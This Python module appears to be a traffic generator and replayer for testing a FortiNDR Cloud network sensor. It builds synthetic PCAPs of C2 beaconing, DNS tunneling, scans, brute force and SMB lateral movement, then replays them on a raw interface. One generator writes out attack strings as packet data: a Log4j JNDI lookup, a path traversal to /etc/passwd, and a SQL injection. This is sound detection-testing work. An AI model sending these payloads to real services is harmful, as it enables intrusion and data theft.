"""FortiNDR Cloud sensor traffic: PCAP generator, reader and replayer (pure stdlib).

FortiNDR Cloud sensors analyse traffic seen on a mirror/TAP/SPAN interface. To "inject" a pcap you replay it on
the interface that feeds the sensor (needs root/CAP_NET_RAW on Linux). Synthetic pcaps carry protocol-level
indicators (beacon cadence, DNS tunnel labels, DGA NXDOMAINs, scans, SMB fan-out, IDS test strings), not malware.
"""
import os, struct, socket, random, time, threading, hashlib

PCAP_DIR = None  # set by app


def csum(b):
    if len(b) % 2: b += b"\0"
    s = sum(struct.unpack("!%dH" % (len(b) // 2), b)); s = (s >> 16) + (s & 0xFFFF); s += s >> 16
    return ~s & 0xFFFF


def mac(ip):
    p = [int(x) for x in ip.split(".")]; return bytes([0x02, 0x00] + p)


def ip_packet(src, dst, proto, payload, ident=0, ttl=64):
    hdr = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(payload), ident & 0xFFFF, 0x4000, ttl, proto, 0, socket.inet_aton(src), socket.inet_aton(dst))
    hdr = hdr[:10] + struct.pack("!H", csum(hdr)) + hdr[12:]
    return hdr + payload


def l4_csum(src, dst, proto, seg):
    ph = socket.inet_aton(src) + socket.inet_aton(dst) + struct.pack("!BBH", 0, proto, len(seg))
    return csum(ph + seg)


def tcp_seg(src, dst, sp, dp, seq, ack, flags, payload=b"", win=64240):
    h = struct.pack("!HHIIBBHHH", sp, dp, seq & 0xFFFFFFFF, ack & 0xFFFFFFFF, 5 << 4, flags, win, 0, 0)
    c = l4_csum(src, dst, 6, h + payload)
    return h[:16] + struct.pack("!H", c) + h[18:] + payload


def udp_dgram(src, dst, sp, dp, payload):
    h = struct.pack("!HHHH", sp, dp, 8 + len(payload), 0); c = l4_csum(src, dst, 17, h + payload) or 0xFFFF
    return h[:6] + struct.pack("!H", c) + payload


def frame(src, dst, proto, l4, ident=0):
    return mac(dst) + mac(src) + b"\x08\x00" + ip_packet(src, dst, proto, l4, ident)


class Cap:
    def __init__(self, t0=None, seed=None):
        self.pk = []; self.t = t0 or time.time(); self.r = random.Random(seed); self.id = self.r.randint(1, 60000)

    def add(self, ts, data): self.id += 1; self.pk.append((ts, data))

    def tcp(self, t, src, sp, dst, dp, c2s=(), s2c=(), rtt=0.02, close=True, reset=False):
        cs, ss = self.r.randint(1, 2**31), self.r.randint(1, 2**31)
        add = lambda ts, s, d, a, b, seq, ack, fl, pl=b"": self.add(ts, frame(s, d, 6, tcp_seg(s, d, a, b, seq, ack, fl, pl), self.id))
        add(t, src, dst, sp, dp, cs, 0, 0x02); t += rtt
        if reset: add(t, dst, src, dp, sp, 0, cs + 1, 0x14); return t
        add(t, dst, src, dp, sp, ss, cs + 1, 0x12); t += rtt
        add(t, src, dst, sp, dp, cs + 1, ss + 1, 0x10); cs += 1; ss += 1
        for i in range(max(len(c2s), len(s2c))):
            if i < len(c2s):
                p = c2s[i]
                for o in range(0, len(p), 1400):
                    ch = p[o:o + 1400]; t += 0.001; add(t, src, dst, sp, dp, cs, ss, 0x18, ch); cs += len(ch)
                t += rtt; add(t, dst, src, dp, sp, ss, cs, 0x10)
            if i < len(s2c):
                p = s2c[i]
                for o in range(0, len(p), 1400):
                    ch = p[o:o + 1400]; t += 0.001; add(t, dst, src, dp, sp, ss, cs, 0x18, ch); ss += len(ch)
                t += rtt; add(t, src, dst, sp, dp, cs, ss, 0x10)
        if close:
            t += rtt; add(t, src, dst, sp, dp, cs, ss, 0x11); t += rtt; add(t, dst, src, dp, sp, ss, cs + 1, 0x11); t += rtt; add(t, src, dst, sp, dp, cs + 1, ss + 1, 0x10)
        return t

    def dns(self, t, src, resolver, name, qtype=1, rcode=0, answer=None):
        tid = self.r.randint(0, 65535)
        q = b"".join(bytes([len(p)]) + p.encode() for p in name.split(".")) + b"\0" + struct.pack("!HH", qtype, 1)
        sp = self.r.randint(33000, 65000)
        self.add(t, frame(src, resolver, 17, udp_dgram(src, resolver, sp, 53, struct.pack("!HHHHHH", tid, 0x0100, 1, 0, 0, 0) + q), self.id))
        flags = 0x8180 | rcode
        ans = b""; an = 0
        if rcode == 0:
            if qtype == 16:
                txt = b"v=" + os.urandom(8).hex().encode(); ans = b"\xc0\x0c" + struct.pack("!HHIH", 16, 1, 60, len(txt) + 1) + bytes([len(txt)]) + txt
            else:
                ans = b"\xc0\x0c" + struct.pack("!HHIH", 1, 1, 60, 4) + socket.inet_aton(answer or "203.0.113.9")
            an = 1
        self.add(t + 0.01, frame(resolver, src, 17, udp_dgram(resolver, src, 53, sp, struct.pack("!HHHHHH", tid, flags, 1, an, 0, 0) + q + ans), self.id))

    def write(self, path):
        with open(path, "wb") as f:
            f.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1))
            for ts, d in sorted(self.pk, key=lambda x: x[0]):
                f.write(struct.pack("<IIII", int(ts), int((ts % 1) * 1e6), len(d), len(d))); f.write(d)
        return len(self.pk)


KINDS = {
    "beacon": "HTTP C2 beaconing (fixed interval, small POSTs with jitter)",
    "dns_tunnel": "DNS tunneling (long high-entropy TXT/A labels to one domain)",
    "dga": "DGA (many NXDOMAIN lookups of random domains)",
    "port_scan": "Internal port scan (SYN sweep, RST replies)",
    "ssh_bruteforce": "SSH brute force (many short connections to port 22)",
    "smb_lateral": "SMB lateral movement (fan-out to many hosts on 445)",
    "exfil": "Large outbound upload (multi-MB HTTP POST)",
    "ids_signatures": "Inert IDS test strings (Log4j JNDI probe, path traversal, SQLi) in HTTP requests",
    "mixed": "Mixed bundle of all of the above",
}


def generate(kind, path, src="10.20.1.15", dst="203.0.113.77", count=0, interval=30, seed=None, resolver="10.20.0.53", domain="cdn-static-sync.test"):
    c = Cap(time.time(), seed); r = c.r; t = c.t
    rnd = lambda n: "".join(r.choice("abcdefghijklmnopqrstuvwxyz0123456789") for _ in range(n))
    kinds = list(KINDS)[:-1] if kind == "mixed" else [kind]
    for k in kinds:
        n = count or {"beacon": 40, "dns_tunnel": 200, "dga": 80, "port_scan": 300, "ssh_bruteforce": 40, "smb_lateral": 25, "exfil": 1, "ids_signatures": 12}[k]
        tt = t
        if k == "beacon":
            for i in range(n):
                body = ("id=%s&st=%d" % (rnd(12), i)).encode()
                req = b"POST /gate.php HTTP/1.1\r\nHost: " + domain.encode() + b"\r\nUser-Agent: Mozilla/4.0 (compatible; MSIE 7.0)\r\nContent-Length: %d\r\n\r\n" % len(body) + body
                c.tcp(tt, src, r.randint(33000, 65000), dst, 80, [req], [b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok"])
                tt += interval + r.uniform(-2, 2)
        elif k == "dns_tunnel":
            for i in range(n):
                c.dns(tt, src, resolver, "%s.%s.%s" % (rnd(30), rnd(30), domain), qtype=r.choice([16, 16, 1])); tt += r.uniform(0.05, 0.4)
        elif k == "dga":
            for i in range(n):
                c.dns(tt, src, resolver, "%s.test" % rnd(r.randint(12, 20)), rcode=3); tt += r.uniform(0.1, 1.0)
        elif k == "port_scan":
            tgt = ".".join(src.split(".")[:3] + ["50"])
            for p in r.sample(range(1, 10000), n):
                c.tcp(tt, src, r.randint(33000, 65000), tgt, p, reset=True, rtt=0.001); tt += 0.01
        elif k == "ssh_bruteforce":
            tgt = ".".join(src.split(".")[:3] + ["60"])
            for i in range(n):
                c.tcp(tt, dst, r.randint(33000, 65000), tgt, 22, [b"SSH-2.0-libssh_0.9.6\r\n", os.urandom(300)], [b"SSH-2.0-OpenSSH_9.6\r\n", os.urandom(400)]); tt += r.uniform(0.3, 1.2)
        elif k == "smb_lateral":
            neg = b"\x00\x00\x00\x85\xfeSMB@\x00" + os.urandom(120)
            for i in range(n):
                tgt = ".".join(src.split(".")[:2] + [str(r.randint(1, 8)), str(r.randint(20, 250))])
                c.tcp(tt, src, r.randint(33000, 65000), tgt, 445, [neg, b"\x00\x00\x00\x60\xfeSMB@\x00" + b"\\\\%s\\ADMIN$" % tgt.encode() + os.urandom(40)], [os.urandom(120)]); tt += r.uniform(0.5, 2)
        elif k == "exfil":
            size = 3 * 1024 * 1024
            req = b"POST /upload HTTP/1.1\r\nHost: " + domain.encode() + b"\r\nContent-Length: %d\r\n\r\n" % size + os.urandom(size)
            c.tcp(tt, src, r.randint(33000, 65000), dst, 80, [req], [b"HTTP/1.1 200 OK\r\nContent-Length: 0\r\n\r\n"])
        elif k == "ids_signatures":
            web = ".".join(src.split(".")[:2] + ["0", "40"])
            reqs = [b"GET /?x=${jndi:ldap://" + domain.encode() + b"/a} HTTP/1.1\r\nHost: " + web.encode() + b"\r\nUser-Agent: ${jndi:ldap://" + domain.encode() + b"/b}\r\n\r\n",
                    b"GET /download?file=../../../../etc/passwd HTTP/1.1\r\nHost: " + web.encode() + b"\r\n\r\n",
                    b"GET /item?id=1%27%20OR%20%271%27=%271 HTTP/1.1\r\nHost: " + web.encode() + b"\r\n\r\n"]
            for i in range(n):
                c.tcp(tt, dst, r.randint(33000, 65000), web, 80, [reqs[i % 3]], [b"HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\n\r\n"]); tt += r.uniform(0.5, 3)
    return c.write(path)


# ------------------------------------------------------------------ reader
def read_pcap(path):
    with open(path, "rb") as f: d = f.read()
    m = d[:4]
    if m in (b"\xd4\xc3\xb2\xa1", b"\x4d\x3c\xb2\xa1", b"\xa1\xb2\xc3\xd4", b"\xa1\xb2\x3c\x4d"):
        le = m in (b"\xd4\xc3\xb2\xa1", b"\x4d\x3c\xb2\xa1"); nano = m in (b"\x4d\x3c\xb2\xa1", b"\xa1\xb2\x3c\x4d"); e = "<" if le else ">"
        link = struct.unpack(e + "I", d[20:24])[0]; pos = 24; out = []
        while pos + 16 <= len(d):
            s, us, cl, ol = struct.unpack(e + "IIII", d[pos:pos + 16]); pos += 16
            out.append((s + us / (1e9 if nano else 1e6), d[pos:pos + cl])); pos += cl
        return link, out
    if m == b"\x0a\x0d\x0d\x0a":  # pcapng (EPB only)
        pos = 0; out = []; link = 1; tsres = 1e-6; e = "<"
        while pos + 12 <= len(d):
            bt, bl = struct.unpack(e + "II", d[pos:pos + 8])
            if bl < 12: break
            body = d[pos + 8:pos + bl - 4]
            if bt == 0x0A0D0D0A: e = "<" if body[:4] == b"\x4d\x3c\x2b\x1a" else ">"
            elif bt == 1: link = struct.unpack(e + "H", body[:2])[0]
            elif bt == 6:
                _, th, tl, cl, ol = struct.unpack(e + "IIIII", body[:20]); out.append((((th << 32) | tl) * tsres, body[20:20 + cl]))
            pos += bl
        return link, out
    raise ValueError("Not a pcap/pcapng file")


def info(path):
    link, pk = read_pcap(path)
    return {"packets": len(pk), "duration": round(pk[-1][0] - pk[0][0], 2) if pk else 0, "bytes": sum(len(p[1]) for p in pk), "linktype": link}


# ------------------------------------------------------------------ replay
def _rewrite(data, ipmap, smac, dmac):
    b = bytearray(data)
    if smac: b[6:12] = smac
    if dmac: b[0:6] = dmac
    if ipmap and len(b) > 34 and b[12:14] == b"\x08\x00":
        ihl = (b[14] & 0xF) * 4; changed = False
        for off in (26, 30):
            ip = socket.inet_ntoa(bytes(b[off:off + 4]))
            if ip in ipmap: b[off:off + 4] = socket.inet_aton(ipmap[ip]); changed = True
        if changed:
            b[24:26] = b"\0\0"; b[24:26] = struct.pack("!H", csum(bytes(b[14:14 + ihl])))
            proto = b[23]; l4 = 14 + ihl; src = socket.inet_ntoa(bytes(b[26:30])); dst = socket.inet_ntoa(bytes(b[30:34]))
            if proto == 6 and len(b) >= l4 + 18:
                b[l4 + 16:l4 + 18] = b"\0\0"; b[l4 + 16:l4 + 18] = struct.pack("!H", l4_csum(src, dst, 6, bytes(b[l4:])))
            elif proto == 17 and len(b) >= l4 + 8:
                b[l4 + 6:l4 + 8] = b"\0\0"; b[l4 + 6:l4 + 8] = struct.pack("!H", l4_csum(src, dst, 17, bytes(b[l4:])) or 0xFFFF)
    return bytes(b)


def ifaces():
    try: return sorted(os.listdir("/sys/class/net"))
    except Exception: return []


class Replay:
    def __init__(self, path, iface, speed=1.0, loops=1, pps=0, ipmap=None, smac=None, dmac=None):
        self.path, self.iface, self.speed, self.loops, self.pps = path, iface, float(speed), int(loops), float(pps or 0)
        self.ipmap = ipmap or {}; self.smac = bytes.fromhex(smac.replace(":", "")) if smac else None; self.dmac = bytes.fromhex(dmac.replace(":", "")) if dmac else None
        self.stop = threading.Event()
        self.st = dict(status="starting", sent=0, bytes=0, loop=0, total=0, error="", started=time.time(), ended=None)
        self.th = threading.Thread(target=self.run, daemon=True)

    def run(self):
        try:
            link, pk = read_pcap(self.path)
            if link != 1: raise ValueError("Only Ethernet (linktype 1) captures can be replayed, got %s" % link)
            if not pk: raise ValueError("Empty capture")
            self.st["total"] = len(pk) * max(1, self.loops)
            if not hasattr(socket, "AF_PACKET"): raise RuntimeError("Replay needs Linux (AF_PACKET).")
            try:
                s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW); s.bind((self.iface, 0))
            except PermissionError:
                raise RuntimeError("Permission denied: run SecGen as root or give it CAP_NET_RAW (Docker: --cap-add=NET_RAW, --network host).")
            except OSError as ex:
                raise RuntimeError("Cannot open interface %r: %s" % (self.iface, ex))
            self.st["status"] = "running"; first = pk[0][0]; n = 0
            while (self.loops == 0 or n < self.loops) and not self.stop.is_set():
                self.st["loop"] = n + 1; t0 = time.perf_counter(); last = t0
                for ts, data in pk:
                    if self.stop.is_set(): break
                    if self.speed > 0:
                        due = t0 + (ts - first) / self.speed
                        while True:
                            w = due - time.perf_counter()
                            if w <= 0 or self.stop.is_set(): break
                            time.sleep(min(w, 0.2))
                    if self.pps > 0:
                        gap = 1.0 / self.pps; w = last + gap - time.perf_counter()
                        if w > 0: time.sleep(w)
                        last = time.perf_counter()
                    if self.ipmap or self.smac or self.dmac: data = _rewrite(data, self.ipmap, self.smac, self.dmac)
                    s.send(data); self.st["sent"] += 1; self.st["bytes"] += len(data)
                n += 1
            s.close(); self.st["status"] = "stopped" if self.stop.is_set() else "done"
        except Exception as ex:
            self.st["status"] = "error"; self.st["error"] = str(ex)
        self.st["ended"] = time.time()


CUR = {"job": None}
